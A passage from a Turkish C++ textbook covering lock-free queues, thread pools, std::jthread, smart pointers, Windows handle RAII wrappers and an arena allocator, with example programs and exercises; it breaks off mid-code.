    std::lock_guard<std::mutex> lockA(mutexA);  // A'yı bekle → DEADLOCK!
}

// ÇÖZÜM: std::scoped_lock (C++17) — birden fazla mutex'i aynı anda kitle
void SafeThread1() {
    std::scoped_lock lock(mutexA, mutexB);  // İkisini birden atomik kitle
    // Deadlock imkansız!
}
```

---

## 18.4 — 🏭 Proje: Lock-Free Concurrent Queue (MPSC)

Mutex kullanmadan, `std::atomic` ve CAS (Compare-And-Swap) ile thread-safe queue. Yüksek performans gereken sistemlerde (trading, game engine, driver) kullanılır:

```cpp
// lockfree_queue.cpp
// Derleme: cl /EHsc /W4 /std:c++17 lockfree_queue.cpp
//
// Multiple-Producer, Single-Consumer (MPSC) lock-free queue.
// Mutex YOK — sadece atomic operasyonlar.
// Cache-line padding ile false sharing önlenir.

#include <atomic>
#include <iostream>
#include <thread>
#include <vector>
#include <chrono>
#include <cassert>

// Cache-line boyutu — false sharing'i önlemek için padding
constexpr size_t CACHE_LINE = 64;

template<typename T, size_t Capacity = 65536>
class LockFreeQueue {
private:
    struct alignas(CACHE_LINE) PaddedAtomic {
        std::atomic<size_t> value{0};
    };
    
    // Ring buffer
    struct Cell {
        std::atomic<size_t> sequence;
        T data;
    };
    
    alignas(CACHE_LINE) Cell buffer_[Capacity];
    alignas(CACHE_LINE) PaddedAtomic enqueuePos_;  // Producer'ların yazma pozisyonu
    alignas(CACHE_LINE) PaddedAtomic dequeuePos_;  // Consumer'ın okuma pozisyonu
    
public:
    LockFreeQueue() {
        for (size_t i = 0; i < Capacity; i++) {
            buffer_[i].sequence.store(i, std::memory_order_relaxed);
        }
    }
    
    // ── Eleman ekle (birden fazla thread çağırabilir) ──
    bool Enqueue(const T& item) {
        size_t pos = enqueuePos_.value.load(std::memory_order_relaxed);
        
        while (true) {
            Cell& cell = buffer_[pos & (Capacity - 1)]; // Modüler index
            size_t seq = cell.sequence.load(std::memory_order_acquire);
            intptr_t diff = static_cast<intptr_t>(seq) - static_cast<intptr_t>(pos);
            
            if (diff == 0) {
                // Bu hücre yazılmaya hazır
                // CAS: pos'u bir artır. Başka thread araya girmediyse başarılı.
                if (enqueuePos_.value.compare_exchange_weak(
                        pos, pos + 1, std::memory_order_relaxed)) {
                    cell.data = item;
                    cell.sequence.store(pos + 1, std::memory_order_release);
                    return true;
                }
                // CAS başarısız → başka thread araya girdi, tekrar dene
            }
            else if (diff < 0) {
                // Kuyruk dolu
                return false;
            }
            else {
                // Başka bir thread bu pozisyonu aldı, güncelle
                pos = enqueuePos_.value.load(std::memory_order_relaxed);
            }
        }
    }
    
    // ── Eleman al (tek thread çağırmalı — SPSC/MPSC) ──
    bool Dequeue(T& item) {
        size_t pos = dequeuePos_.value.load(std::memory_order_relaxed);
        
        Cell& cell = buffer_[pos & (Capacity - 1)];
        size_t seq = cell.sequence.load(std::memory_order_acquire);
        intptr_t diff = static_cast<intptr_t>(seq) - static_cast<intptr_t>(pos + 1);
        
        if (diff == 0) {
            // Veri hazır
            dequeuePos_.value.store(pos + 1, std::memory_order_relaxed);
            item = cell.data;
            cell.sequence.store(pos + Capacity, std::memory_order_release);
            return true;
        }
        
        return false; // Kuyruk boş
    }
};

int main() {
    std::cout << "=== Lock-Free Queue Benchmark ===" << std::endl;
    
    LockFreeQueue<int> queue;
    constexpr int ITEMS_PER_THREAD = 1'000'000;
    constexpr int PRODUCER_COUNT = 4;
    constexpr int TOTAL_ITEMS = ITEMS_PER_THREAD * PRODUCER_COUNT;
    
    std::atomic<int> produced{0};
    std::atomic<int> consumed{0};
    std::atomic<bool> done{false};
    
    auto start = std::chrono::steady_clock::now();
    
    // Producer thread'leri
    std::vector<std::thread> producers;
    for (int p = 0; p < PRODUCER_COUNT; p++) {
        producers.emplace_back([&queue, &produced, p]() {
            for (int i = 0; i < ITEMS_PER_THREAD; i++) {
                int value = p * ITEMS_PER_THREAD + i;
                while (!queue.Enqueue(value)) {
                    std::this_thread::yield(); // Kuyruk doluysa CPU'yu bırak
                }
                produced.fetch_add(1, std::memory_order_relaxed);
            }
        });
    }
    
    // Consumer thread (tek)
    std::thread consumer([&queue, &consumed, &done]() {
        int value;
        while (!done.load(std::memory_order_relaxed) || consumed < TOTAL_ITEMS) {
            if (queue.Dequeue(value)) {
                consumed.fetch_add(1, std::memory_order_relaxed);
            } else {
                std::this_thread::yield();
            }
        }
    });
    
    for (auto& p : producers) p.join();
    done.store(true, std::memory_order_relaxed);
    
    // Consumer'ın kalan elemanları bitirmesini bekle
    while (consumed.load() < TOTAL_ITEMS) {
        int value;
        if (queue.Dequeue(value)) consumed.fetch_add(1);
    }
    consumer.join();
    
    auto elapsed = std::chrono::duration_cast<std::chrono::microseconds>(
        std::chrono::steady_clock::now() - start
    ).count();
    
    std::cout << "Producer     : " << PRODUCER_COUNT << " thread" << std::endl;
    std::cout << "Toplam eleman: " << TOTAL_ITEMS << std::endl;
    std::cout << "Uretilen     : " << produced.load() << std::endl;
    std::cout << "Tuketilen    : " << consumed.load() << std::endl;
    std::cout << "Sure         : " << elapsed << " us" << std::endl;
    std::cout << "Throughput   : " 
              << (static_cast<double>(TOTAL_ITEMS) / elapsed * 1'000'000) 
              << " ops/sec" << std::endl;
    
    assert(produced.load() == TOTAL_ITEMS);
    assert(consumed.load() == TOTAL_ITEMS);
    std::cout << "\n[OK] Tum elemanlar dogru uretildi ve tuketildi." << std::endl;
    
    return 0;
}
```

---

## 18.5 — 🏭 Proje: Production-Grade Thread Pool

Gerçek uygulamalarda her iş için yeni thread oluşturmak pahalıdır. Thread pool, sabit sayıda thread'i yeniden kullanır:

```cpp
// thread_pool.hpp
// Kullanım: ThreadPool pool(8); auto future = pool.Submit([]{ return 42; });
//
// Özellikler:
// - Sabit thread havuzu
// - std::future ile sonuç takibi
// - Graceful shutdown
// - std::function<void()> ile type-erased görev kuyruğu

#pragma once
#include <thread>
#include <vector>
#include <queue>
#include <mutex>
#include <condition_variable>
#include <functional>
#include <future>
#include <stdexcept>

class ThreadPool {
private:
    std::vector<std::thread> workers_;
    std::queue<std::function<void()>> tasks_;
    
    std::mutex mutex_;
    std::condition_variable cv_;
    bool stop_ = false;

public:
    explicit ThreadPool(size_t threadCount = std::thread::hardware_concurrency()) {
        for (size_t i = 0; i < threadCount; i++) {
            workers_.emplace_back([this]() {
                while (true) {
                    std::function<void()> task;
                    {
                        std::unique_lock<std::mutex> lock(mutex_);
                        cv_.wait(lock, [this] { return stop_ || !tasks_.empty(); });
                        
                        if (stop_ && tasks_.empty()) return;
                        
                        task = std::move(tasks_.front());
                        tasks_.pop();
                    }
                    task(); // Kilidi bıraktıktan SONRA çalıştır
                }
            });
        }
    }
    
    // ── Görev gönder, future al ──
    // Template: herhangi bir callable (lambda, function, functor)
    // packaged_task ile sarmalayarak future döndürüyoruz
    template<typename F, typename... Args>
    auto Submit(F&& f, Args&&... args) 
        -> std::future<std::invoke_result_t<F, Args...>> 
    {
        using ReturnType = std::invoke_result_t<F, Args...>;
        
        auto task = std::make_shared<std::packaged_task<ReturnType()>>(
            std::bind(std::forward<F>(f), std::forward<Args>(args)...)
        );
        
        std::future<ReturnType> result = task->get_future();
        
        {
            std::lock_guard<std::mutex> lock(mutex_);
            if (stop_) throw std::runtime_error("Pool kapatildi!");
            tasks_.emplace([task]() { (*task)(); });
        }
        cv_.notify_one();
        
        return result;
    }
    
    ~ThreadPool() {
        {
            std::lock_guard<std::mutex> lock(mutex_);
            stop_ = true;
        }
        cv_.notify_all();
        for (auto& w : workers_) w.join();
    }
    
    size_t ThreadCount() const { return workers_.size(); }
};
```

```cpp
// thread_pool_demo.cpp
// Derleme: cl /EHsc /W4 /std:c++17 thread_pool_demo.cpp
// thread_pool.hpp ile aynı dizinde olmalı

#include "thread_pool.hpp"
#include <iostream>
#include <cmath>
#include <chrono>
#include <numeric>

// CPU-yoğun iş: büyük sayının asal olup olmadığını kontrol et
bool IsPrime(uint64_t n) {
    if (n < 2) return false;
    if (n < 4) return true;
    if (n % 2 == 0 || n % 3 == 0) return false;
    for (uint64_t i = 5; i * i <= n; i += 6) {
        if (n % i == 0 || n % (i + 2) == 0) return false;
    }
    return true;
}

int main() {
    std::cout << "=== Thread Pool Demo ===" << std::endl;
    
    size_t threadCount = std::thread::hardware_concurrency();
    ThreadPool pool(threadCount);
    std::cout << "[+] Pool olusturuldu: " << threadCount << " thread\n" << std::endl;
    
    // ── Test 1: Paralel asal sayı kontrolü ──
    std::cout << "--- Test: Paralel Asal Sayi Kontrolu ---" << std::endl;
    
    std::vector<uint64_t> numbers = {
        999999999999999989ULL, 999999999999999877ULL,
        999999999999999613ULL, 1000000000000000003ULL,
        982451653ULL, 999999999999999877ULL,
        104729ULL, 104743ULL
    };
    
    auto start = std::chrono::steady_clock::now();
    
    // Her sayı için bir görev gönder
    std::vector<std::future<bool>> futures;
    for (auto n : numbers) {
        futures.push_back(pool.Submit(IsPrime, n));
    }
    
    // Sonuçları topla
    for (size_t i = 0; i < numbers.size(); i++) {
        bool result = futures[i].get(); // Bitene kadar bekle
        std::cout << "  " << numbers[i] << " → " 
                  << (result ? "ASAL" : "ASAL DEGIL") << std::endl;
    }
    
    auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - start
    ).count();
    
    std::cout << "  Sure: " << elapsed << " ms\n" << std::endl;
    
    // ── Test 2: 10000 kısa görev (overhead testi) ──
    std::cout << "--- Test: 10000 Kisa Gorev ---" << std::endl;
    
    start = std::chrono::steady_clock::now();
    
    std::atomic<int> tasksDone{0};
    std::vector<std::future<int>> shortFutures;
    
    for (int i = 0; i < 10000; i++) {
        shortFutures.push_back(pool.Submit([&tasksDone, i]() -> int {
            tasksDone.fetch_add(1, std::memory_order_relaxed);
            return i * i;
        }));
    }
    
    // Hepsinin bitmesini bekle
    int64_t sum = 0;
    for (auto& f : shortFutures) sum += f.get();
    
    elapsed = std::chrono::duration_cast<std::chrono::microseconds>(
        std::chrono::steady_clock::now() - start
    ).count();
    
    std::cout << "  Tamamlanan: " << tasksDone.load() << std::endl;
    std::cout << "  Sure: " << elapsed << " us" << std::endl;
    std::cout << "  Gorev basi: " << (elapsed * 1000 / 10000) << " ns" << std::endl;
    
    return 0;
}
```

---

## 18.6 — std::jthread ve Cooperative Cancellation (C++20)

```cpp
// jthread_demo.cpp — C++20 jthread: otomatik join + iptal mekanizması
// Derleme: cl /EHsc /W4 /std:c++20 jthread_demo.cpp

#include <iostream>
#include <thread>
#include <chrono>

int main() {
    std::cout << "=== std::jthread Demo ===" << std::endl;
    
    // std::jthread vs std::thread farkları:
    // 1. Destructor'da otomatik join (std::thread'de unutursanız → terminate!)
    // 2. stop_token ile cooperative cancellation
    
    // stop_token: thread'e "dur" sinyali göndermenin güvenli yolu
    std::jthread worker([](std::stop_token stoken) {
        int iteration = 0;
        while (!stoken.stop_requested()) { // "Dur" sinyali geldi mi?
            std::cout << "  Calisiyorum... iterasyon " << ++iteration << std::endl;
            std::this_thread::sleep_for(std::chrono::milliseconds(300));
        }
        std::cout << "  [Thread] Durdurma sinyali alindi, temizlik yapiliyor..." 
                  << std::endl;
        // Kaynakları temizle, dosyaları kapat, vs.
        std::cout << "  [Thread] Temiz cikis." << std::endl;
    });
    
    std::this_thread::sleep_for(std::chrono::seconds(2));
    
    std::cout << "[Main] Durdurma sinyali gonderiliyor..." << std::endl;
    worker.request_stop(); // Thread'e dur sinyali gönder
    
    // jthread destructor'da otomatik join — worker.join() gerekmiyor!
    std::cout << "[Main] Bitti." << std::endl;
    
    return 0;
}
```

---

## 18.7 — Bölüm Özeti

| Proje / Kavram | Teknik | Karmaşıklık |
|----------------|--------|-------------|
| Data Race & Mutex | `std::mutex`, `std::lock_guard`, `std::scoped_lock` | 🟢 Temel |
| `file_hasher.cpp` | Producer-consumer pattern, ThreadSafeQueue, BCrypt SHA-256 | 🟠 Pratik |
| `lockfree_queue.cpp` | Lock-free MPSC ring buffer, CAS, cache-line padding | 🔴 İleri |
| `thread_pool.hpp` | `std::packaged_task`, `std::future`, type-erased task queue | 🔴 Production |
| `jthread_demo.cpp` | C++20 cooperative cancellation, `std::stop_token` | 🟡 Modern |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Parallel grep" (Orta)

Thread pool kullanarak bir dizindeki tüm `.cpp`, `.h`, `.txt` dosyalarında pattern arama:
- Her dosya bir task olarak pool'a gönderilsin
- Sonuçlar (dosya:satır:eşleşme) thread-safe şekilde toplanıp gösterilsin
- Performansı tek thread ile karşılaştır

### Ödev 2: "Work-Stealing Thread Pool" (İleri)

Thread pool'u geliştir:
- Her thread'in kendi local queue'su olsun (cache-friendly)
- İşi biten thread, başka thread'in kuyruğundan iş çalsın (work-stealing)
- Benchmark ile standart thread pool'a göre speedup ölç

### Ödev 3: "Concurrent HashMap" (İleri)

Lock-free veya fine-grained locking ile concurrent hash map:
- `insert()`, `find()`, `erase()` thread-safe
- Striped locking (N mutex, hash % N ile seçim) uygula
- 8 thread'in aynı anda okuma/yazma yaptığı benchmark yaz
- `std::unordered_map` + global mutex ile karşılaştır

---

*Sonraki Bölüm: **Bölüm 19 — Akıllı Pointer'lar, RAII ve Modern Bellek Yönetimi: unique_ptr, shared_ptr, Allocator Tasarımı***


# BÖLÜM 19: Akıllı Pointer'lar, RAII ve Modern Bellek Yönetimi

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"C++'ta bellek sızıntısı yaşıyorsan, modern C++ yazmıyorsundur. 2024'te raw new/delete yazan mühendis, code review'da geri çevrilir."*

---

## 19.0 — Bu Bölümde Ne Öğreneceksin?

- RAII ilkesinin neden C++'ın en önemli paradigması olduğunu
- `unique_ptr`, `shared_ptr`, `weak_ptr` mekanizmalarını iç yapılarıyla (control block, reference counting)
- **Custom deleter** ile Windows handle'larını, COM nesnelerini, kernel kaynaklarını güvenle yönetmeyi
- **Memory pool / arena allocator** yazarak heap allocation'ı sıfıra indirmeyi
- `std::pmr` (Polymorphic Memory Resource) ile allocator'ları production'da kullanmayı
- Gerçek dünyada bellek sızıntısı tespit eden araç yazmayı

---

## 19.1 — RAII: C++'ın Temel Prensibi

### 🏘️ Köylü Mantığı

Bir odaya girdiğinde ışığı açarsın (kaynak edin), çıktığında kapatırsın (kaynak bırak). Ama ya yangın alarmı çalarsa? Panikle koşarken ışığı kapatmayı unutabilirsin. RAII diyor ki: "Kapıya bir sensör koy — oda boşaldığında ışık otomatik kapansın." Bu sensör **destructor**'dır.

### 🔬 Neden RAII?

```cpp
// C stili — sızıntı garantisi YOK
void CStyleDangerous() {
    FILE* f = fopen("data.txt", "r");
    int* arr = (int*)malloc(100 * sizeof(int));
    HANDLE h = CreateFile(L"log.txt", GENERIC_WRITE, 0, NULL, 
                           CREATE_ALWAYS, 0, NULL);
    
    // İş yap...
    if (someError) return; // ← SIZINTI! f, arr, h hepsi sızar!
    
    // Exception fırlasa? → SIZINTI!
    
    fclose(f);
    free(arr);
    CloseHandle(h);
}

// RAII — sızıntı İMKANSIZ
void RaiiStyle() {
    auto f = std::make_unique<std::ifstream>("data.txt");
    auto arr = std::make_unique<int[]>(100);
    // HandleWrapper h("log.txt"); // custom RAII wrapper
    
    if (someError) return; // Destructor'lar otomatik çağrılır ✓
    // Exception? → Stack unwinding ile destructor çağrılır ✓
    // Normal çıkış? → Scope bitince destructor çağrılır ✓
}
```

**Kural:** C++'ta kaynak edinen her nesne, destructor'ında o kaynağı bırakmalıdır. Bu prensip **istisna güvenliği** (exception safety) sağlar.

---

## 19.2 — unique_ptr: Tekil Sahiplik

### 🔬 İç Yapı

```cpp
// unique_ptr basitleştirilmiş implementasyonu:
template<typename T, typename Deleter = std::default_delete<T>>
class MyUniquePtr {
    T* ptr_;
    Deleter deleter_;
    
public:
    explicit MyUniquePtr(T* p = nullptr) : ptr_(p) {}
    
    // Kopyalama YASAK — tek sahiplik garantisi
    MyUniquePtr(const MyUniquePtr&) = delete;
    MyUniquePtr& operator=(const MyUniquePtr&) = delete;
    
    // Taşıma OK — sahiplik transfer edilir
    MyUniquePtr(MyUniquePtr&& other) noexcept : ptr_(other.ptr_) {
        other.ptr_ = nullptr;
    }
    
    ~MyUniquePtr() {
        if (ptr_) deleter_(ptr_); // Destructor'da kaynağı bırak
    }
    
    T* get() const { return ptr_; }
    T& operator*() const { return *ptr_; }
    T* operator->() const { return ptr_; }
    explicit operator bool() const { return ptr_ != nullptr; }
};

// sizeof(unique_ptr<T>) == sizeof(T*) → SIFIR overhead!
// (stateless deleter kullanıldığında)
```

---

## 19.3 — 🏭 Proje: Windows Handle RAII Wrapper'ları

Windows API'si HANDLE döndüren düzinelerce fonksiyona sahiptir. Her birini RAII ile sarmalamak, sızıntıyı imkansız kılar:

```cpp
// win_raii.hpp — Windows kaynakları için RAII wrapper kütüphanesi
// Her projede include edilerek kullanılır
// Tüm Windows handle tiplerini güvenle yönetir

#pragma once
#include <Windows.h>
#include <memory>
#include <string>
#include <stdexcept>

// ══════════════════════════════════════════════════
// 1. Generic HANDLE wrapper (CreateFile, OpenProcess, CreateThread...)
// ══════════════════════════════════════════════════
struct HandleDeleter {
    void operator()(HANDLE h) const {
        if (h && h != INVALID_HANDLE_VALUE) {
            CloseHandle(h);
        }
    }
};

// INVALID_HANDLE_VALUE döndüren API'ler için (CreateFile)
struct InvalidHandleDeleter {
    void operator()(HANDLE h) const {
        if (h != INVALID_HANDLE_VALUE) {
            CloseHandle(h);
        }
    }
};

// Kullanım: UniqueHandle h(OpenProcess(...));
using UniqueHandle = std::unique_ptr<void, HandleDeleter>;

// Yardımcı: OpenProcess'i RAII ile sar
inline UniqueHandle SafeOpenProcess(DWORD access, DWORD pid) {
    HANDLE h = OpenProcess(access, FALSE, pid);
    if (!h) throw std::runtime_error("OpenProcess basarisiz: " + 
                                      std::to_string(GetLastError()));
    return UniqueHandle(h);
}

// Yardımcı: CreateFile'ı RAII ile sar
inline UniqueHandle SafeCreateFile(const wchar_t* path, DWORD access,
                                    DWORD creation = OPEN_EXISTING) {
    HANDLE h = CreateFileW(path, access, FILE_SHARE_READ, nullptr,
                           creation, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE)
        throw std::runtime_error("CreateFile basarisiz: " + 
                                  std::to_string(GetLastError()));
    return UniqueHandle(h);
}

// ══════════════════════════════════════════════════
// 2. Registry Key wrapper
// ══════════════════════════════════════════════════
struct RegKeyDeleter {
    void operator()(HKEY h) const {
        if (h) RegCloseKey(h);
    }
};
using UniqueRegKey = std::unique_ptr<std::remove_pointer_t<HKEY>, RegKeyDeleter>;

inline UniqueRegKey SafeRegOpenKey(HKEY parent, const wchar_t* subKey,
                                    REGSAM access = KEY_READ) {
    HKEY hKey = nullptr;
    LONG result = RegOpenKeyExW(parent, subKey, 0, access, &hKey);
    if (result != ERROR_SUCCESS)
        throw std::runtime_error("RegOpenKey basarisiz: " + std::to_string(result));
    return UniqueRegKey(hKey);
}

// ══════════════════════════════════════════════════
// 3. VirtualAlloc wrapper
// ══════════════════════════════════════════════════
struct VirtualFreeDeleter {
    void operator()(void* p) const {
        if (p) VirtualFree(p, 0, MEM_RELEASE);
    }
};
using UniqueVirtualMem = std::unique_ptr<void, VirtualFreeDeleter>;

inline UniqueVirtualMem SafeVirtualAlloc(size_t size, DWORD protect = PAGE_READWRITE) {
    void* p = VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, protect);
    if (!p) throw std::runtime_error("VirtualAlloc basarisiz");
    return UniqueVirtualMem(p);
}

// ══════════════════════════════════════════════════
// 4. Memory-Mapped File wrapper
// ══════════════════════════════════════════════════
struct UnmapViewDeleter {
    void operator()(void* p) const {
        if (p) UnmapViewOfFile(p);
    }
};
using UniqueMappedView = std::unique_ptr<void, UnmapViewDeleter>;

// ══════════════════════════════════════════════════
// 5. FindFirstFile wrapper
// ══════════════════════════════════════════════════
struct FindCloseDeleter {
    void operator()(HANDLE h) const {
        if (h != INVALID_HANDLE_VALUE) FindClose(h);
    }
};
using UniqueFindHandle = std::unique_ptr<void, FindCloseDeleter>;

// ══════════════════════════════════════════════════
// 6. HMODULE wrapper (LoadLibrary/FreeLibrary)
// ══════════════════════════════════════════════════
struct FreeLibraryDeleter {
    void operator()(HMODULE h) const {
        if (h) FreeLibrary(h);
    }
};
using UniqueModule = std::unique_ptr<std::remove_pointer_t<HMODULE>, FreeLibraryDeleter>;

inline UniqueModule SafeLoadLibrary(const wchar_t* dllName) {
    HMODULE h = LoadLibraryW(dllName);
    if (!h) throw std::runtime_error("LoadLibrary basarisiz");
    return UniqueModule(h);
}
```

```cpp
// raii_demo.cpp — RAII wrapper'ları kullanarak güvenli Windows programlama
// Derleme: cl /EHsc /W4 /std:c++17 raii_demo.cpp

#include "win_raii.hpp"
#include <iostream>
#include <vector>

int main() {
    std::cout << "=== RAII Windows Demo ===" << std::endl;
    
    try {
        // ── 1. Process handle — otomatik CloseHandle ──
        auto hProcess = SafeOpenProcess(PROCESS_QUERY_INFORMATION, GetCurrentProcessId());
        std::cout << "[+] Process handle: 0x" << hProcess.get() << std::endl;
        // hProcess scope'tan çıkınca → otomatik CloseHandle!
        
        // ── 2. VirtualAlloc — otomatik VirtualFree ──
        auto mem = SafeVirtualAlloc(4096, PAGE_READWRITE);
        char* data = static_cast<char*>(mem.get());
        strcpy_s(data, 4096, "RAII ile yonetilen bellek!");
        std::cout << "[+] VirtualAlloc: " << data << std::endl;
        // mem scope'tan çıkınca → otomatik VirtualFree!
        
        // ── 3. DLL yükleme — otomatik FreeLibrary ──
        auto hDll = SafeLoadLibrary(L"user32.dll");
        auto msgBoxAddr = GetProcAddress(hDll.get(), "MessageBoxA");
        std::cout << "[+] user32!MessageBoxA: 0x" << std::hex << msgBoxAddr << std::endl;
        // hDll scope'tan çıkınca → otomatik FreeLibrary!
        
        // ── 4. Registry — otomatik RegCloseKey ──
        auto hKey = SafeRegOpenKey(HKEY_LOCAL_MACHINE, 
                                    L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion");
        
        wchar_t prodName[256];
        DWORD size = sizeof(prodName);
        RegQueryValueExW(hKey.get(), L"ProductName", nullptr, nullptr,
                         reinterpret_cast<BYTE*>(prodName), &size);
        std::wcout << L"[+] Windows: " << prodName << std::endl;
        // hKey scope'tan çıkınca → otomatik RegCloseKey!
        
    } catch (const std::exception& e) {
        // Exception fırlasa bile TÜM kaynaklar otomatik temizlenir!
        std::cerr << "[-] Hata: " << e.what() << std::endl;
    }
    
    // Buraya geldiğimizde tüm handle'lar, bellek ve DLL'ler serbest bırakılmış
    std::cout << "\n[OK] Tum kaynaklar otomatik temizlendi." << std::endl;
    
    return 0;
}
```

---

## 19.4 — shared_ptr Derinlemesine: Control Block ve Referans Sayımı

### 🔬 İç Yapı

```
shared_ptr<T> yapısı:

┌──────────────┐
│ shared_ptr   │
│  T* ptr_     │──→ [Nesne verisi]
│  ctrl* ctrl_ │──→ ┌─────────────────────┐
└──────────────┘    │ Control Block        │
                    │  strong_count: 3     │ ← kaç shared_ptr var
                    │  weak_count:   1     │ ← kaç weak_ptr var
                    │  deleter:  del(ptr)  │ ← silme fonksiyonu
                    │  allocator: alloc    │ ← bellek serbest bırakıcı
                    └─────────────────────┘

sizeof(shared_ptr<T>) == 2 * sizeof(void*)  → 16 byte (x64)
(unique_ptr: 8 byte, raw pointer: 8 byte)

Kopyalama: strong_count++ (atomic increment)
Yıkım: strong_count-- (atomic decrement), 0 olunca nesneyi sil
weak_count 0 olunca control block'u sil
```

### 🔬 make_shared vs new

```cpp
// İKİ ayrı allocation (verimsiz):
auto p1 = std::shared_ptr<Widget>(new Widget());
// 1. new Widget() → heap allocation
// 2. control block → heap allocation

// TEK allocation (verimli):
auto p2 = std::make_shared<Widget>();
// 1. Widget + control block TEK büyük blokta → heap allocation
// Cache-friendly, fragment yok, daha hızlı

// make_shared dezavantajı:
// weak_ptr varsa ve Widget büyükse, Widget belleği weak_ptr
// ölene kadar serbest bırakılamaz (control block aynı blokta)
```

---

## 19.5 — weak_ptr ve Circular Reference Sorunu

```cpp
// CIRCULAR REFERENCE — bellek ASLA serbest bırakılmaz!
struct Node {
    std::shared_ptr<Node> next; // ← Sorun: döngüsel referans
    ~Node() { std::cout << "Node yikildi" << std::endl; }
};

void CircularLeak() {
    auto a = std::make_shared<Node>();
    auto b = std::make_shared<Node>();
    a->next = b; // a → b (b'nin strong_count = 2)
    b->next = a; // b → a (a'nın strong_count = 2)
    
    // Fonksiyon bitince: a ve b scope'tan çıkar
    // a'nın strong_count: 2 → 1 (b→a hâlâ var) → SİLİNMEZ!
    // b'nin strong_count: 2 → 1 (a→b hâlâ var) → SİLİNMEZ!
    // Memory leak! Destructor ASLA çağrılmaz!
}

// ÇÖZÜM: weak_ptr ile döngüyü kır
struct SafeNode {
    std::weak_ptr<SafeNode> next; // ← weak_ptr: referans SAYMIYOR
    ~SafeNode() { std::cout << "SafeNode yikildi" << std::endl; }
};

void NoLeak() {
    auto a = std::make_shared<SafeNode>();
    auto b = std::make_shared<SafeNode>();
    a->next = b; // b'nin strong_count hâlâ 1 (weak etkilemez)
    b->next = a; // a'nın strong_count hâlâ 1
    
    // Scope bitince: strong_count 0 olur → ikisi de silinir ✓
}
```

---

## 19.6 — 🏭 Proje: Arena Allocator — Heap'i Bypass Et

Game engine, trading system ve real-time uygulamalarda `malloc`/`new` çok yavaştır (sistem çağrısı, thread lock, fragmantasyon). Arena allocator, büyük bir bloku önceden ayırır ve içinden ultra-hızlı allocation yapar:

```cpp
// arena_allocator.hpp
// Monotonic arena: allocation O(1), deallocation yok (toplu reset)
// Gaming, frame-based allocation, compiler geçici belleği için ideal.

#pragma once
#include <cstddef>
#include <cstdint>
#include <cassert>
#include <new>

class ArenaAllocator {
private:
    uint8_t* buffer_;       // Önceden ayrılmış büyük blok
    size_t   capacity_;     // Toplam kapasite
    size_t   offset_;       // Sonraki allocation'ın başlangıcı
    bool     ownsMemory_;   // Buffer'ı biz mi ayırdık?

public:
    explicit ArenaAllocator(size_t capacity)
        : buffer_(new uint8_t[capacity])
        , capacity_(capacity)
        , offset_(0)
        , ownsMemory_(true) {}
    
    // Harici buffer kullan (stack veya mmap'lenmiş bellek)
    ArenaAllocator(void* buffer, size_t capacity)
        : buffer_(static_cast<uint8_t*>(buffer))
        , capacity_(capacity)
        , offset_(0)
        , ownsMemory_(false) {}
    
    ~ArenaAllocator() {
        if (ownsMemory_) delete[] buffer_;
    }
    
    // Kopyalama yasak
    ArenaAllocator(const ArenaAllocator&) = delete;
    ArenaAllocator& operator=(const ArenaAllocator&) = delete;
    
    // ── Bellek ayır (O(1), thread-safe DEĞİL) ──
    // Alignment: verinin hizalanma gereksinimi (genellikle alignof(T))
    void* Allocate(size_t size, size_t alignment = alignof(std::max_align_t)) {
        // Offset'i hizala: sonraki alignment katına yuvarla
        size_t aligned = (offset_ + alignment - 1) & ~(alignment - 1);
        
        if (aligned + size > capacity_) {
            return nullptr; // Arena dolu!
        }
        
        void* ptr = buffer_ + aligned;
        offset_ = aligned + size;
        return ptr;
    }
    
    // ── Typed allocation ──
    template<typename T, typename... Args>
    T* New(Args&&... args) {
        void* mem = Allocate(sizeof(T), alignof(T));
        if (!mem) return nullptr;
        return new(mem) T(std::forward<Args>(args)...); // Placement new
    }
    
    // ── Array allocation ──
    template<typename T>
    T* NewArray(size_t count) {
        void* mem = Allocate(sizeof(T) * count, alignof(T));
        if (!mem) return nullptr;
        // Elemanları default-construct et
        T* arr = static_cast<T*>(mem);
        for (size_t i = 0; i < count; i++) new(&arr[i]) T();
        return arr;
    }
    
    // ── Toplu sıfırlama — TÜM allocation'ları bir anda serbest bırak ──
    // Tek tek free YOK — bu arena'nın gücü!
    void Reset() { offset_ = 0; }
    
    // İstatistikler
    size_t Used() const { return offset_; }
    size_t Remaining() const { return capacity_ - offset_; }
    size_t Capacity() const { return capacity_; }
};
```

```cpp
// arena_demo.cpp — Arena allocator benchmark
// Derleme: cl /EHsc /W4 /std:c++17 /O2 arena_demo.cpp

#include "arena_allocator.hpp"
#include <iostream>
#include <chrono>
#include <vector>
#include <string>

struct GameEntity {
    float x, y, z;
    float vx, vy, vz;
    int health;
    int team;
    char name[32];
};

int main() {
    std::cout << "=== Arena Allocator Benchmark ===" << std::endl;
    constexpr int COUNT = 1'000'000;
    
    // ── Benchmark 1: new/delete ──
    {
        auto start = std::chrono::steady_clock::now();
        
        std::vector<GameEntity*> entities;
        entities.reserve(COUNT);
        
        for (int i = 0; i < COUNT; i++) {
            entities.push_back(new GameEntity{});
        }
        for (auto* e : entities) delete e;
        
        auto elapsed = std::chrono::duration_cast<std::chrono::microseconds>(
            std::chrono::steady_clock::now() - start
        ).count();
        
        std::cout << "new/delete  : " << elapsed << " us "
                  << "(" << (COUNT * 1000000LL / elapsed) << " alloc/sec)" << std::endl;
    }
    
    // ── Benchmark 2: Arena allocator ──
    {
        ArenaAllocator arena(sizeof(GameEntity) * COUNT + 4096);
        
        auto start = std::chrono::steady_clock::now();
        
        // Allocation
        GameEntity* firstEntity = nullptr;
        for (int i = 0; i < COUNT; i++) {
            auto* e = arena.New<GameEntity>();
            if (i == 0) firstEntity = e;
        }
        
        // Deallocation (toplu reset — O(1)!)
        arena.Reset();
        
        auto elapsed = std::chrono::duration_cast<std::chrono::microseconds>(
            std::chrono::steady_clock::now() - start
        ).count();
        
        std::cout << "Arena       : " << elapsed << " us "
                  << "(" << (COUNT * 1000000LL / std::max(1LL, elapsed)) << " alloc/sec)"
                  << std::endl;
    }
    
    // ── Benchmark 3: Stack buffer arena (heap allocation bile yok) ──
    {
        alignas(64) uint8_t stackBuffer[1024 * 1024]; // 1 MB stack
